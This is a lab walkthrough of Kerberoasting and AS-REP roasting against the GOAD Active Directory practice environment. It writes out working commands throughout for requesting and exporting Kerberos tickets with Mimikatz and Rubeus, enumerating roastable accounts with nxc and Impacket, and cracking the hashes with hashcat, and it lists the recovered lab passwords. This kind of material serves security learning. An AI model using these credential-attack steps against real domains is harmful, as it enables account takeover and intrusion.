# Roasting
## Kerberoasting

Enumerating SPNs:

```shell
setspn -T NORTH -Q */*
```

![north-spns](../../images/ad/goad/north-spns.png)

Following steps have been conducted from a RDP session since a Kerberos error was being returned using Evil-WinRM:

![north-kerberos-error](../../images/ad/goad/north-kerberos-error.png)

Requesting TGS for the three SPNs accounts

```powershell
Add-Type -AssemblyName System.IdentityModel

New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "HTTP/eyrie.north.sevenkingdoms.local"
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "CIFS/thewall.north.sevenkingdoms.local"
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/castelblack.north.sevenkingdoms.local"
```

```shell
klist
```

![north-kerberoasting-tickets](../../images/ad/goad/north-kerberoasting-tickets.png)

Dump tickets using `Invoke-Mimikatz`:

```powershell
Invoke-Mimikatz -Command '"kerberos::list /export"'
```

Convert kirbi tickets to john/hashcat format:

```shell
/usr/share/kerberoast/kirbi2john.py <kirbi ticket path> > <outputpath>
```

And crack each ticket with hashcat:

```shell
hashcat -m 13100 <ticket path> /usr/share/wordlists/rockyou.txt
```

The TGS for `CIFS/thewall.north.sevenkingdoms.local` gets successfully decrypted using rockyou:

![north-kerbearoasting-cracking](../../images/ad/goad/north-kerbearoasting-cracking.png)

User `NORTH\jon.snow`'s password is `iknownothing`.

## AS-REP Roasting

### NORTH.SEVENKINGDOMS.LOCAL

Find AS-REP-roastable users:

```powershell
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $True} -Properties DoesNotRequirePreAuth
```

![north-asreproasting-users](../../images/ad/goad/north-asreproasting-users.png)

Request TGS for `brandon.stark` using `Invoke-Rubeus`:

```powershell
Invoke-Rubeus -Command "asreproast /user:brandon.stark /nowrap"
```

![north-asproasting-request-tgs](../../images/ad/goad/north-asproasting-request-tgs.png)

Crack TGS with hashcat:

```shell
hashcat -m 18200 <ticket> /usr/share/wordlists/rockyou.txt
```

![north-asproasting-cracking](../../images/ad/goad/north-asproasting-cracking.png)

User `NORTH\brandon.stark`'s password is `iseedeadpeople`.

### ESSOS.local

Find AS-REP-roastable users on `essos.local` abusing trust with `sevenkingdoms`:

```shell
nxc ldap essos.local -d SEVENKINGDOMS.local -u cersei.lannister -p il0vejaime --query "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" "samaccountname"
```

![essos-asreproast-enum](../../images/ad/goad/essos-asreproast-enum.png)

Request TGS for `missandei` using Impacket's `GetNPUsers` anonymously:

```shell
impacket-GetNPUsers -no-pass essos.local/missandei
```

![essos-asreproast](../../images/ad/goad/essos-asreproast.png)

Crack the TGS with `hashcat`:

```shell
hashcat -m 18200 missandei.asreproast /usr/share/wordlists/rockyou.txt
```

![essos-asreproast-crack](../../images/ad/goad/essos-asreproast-crack.png)

Password for `missandei` account is `fr3edom`.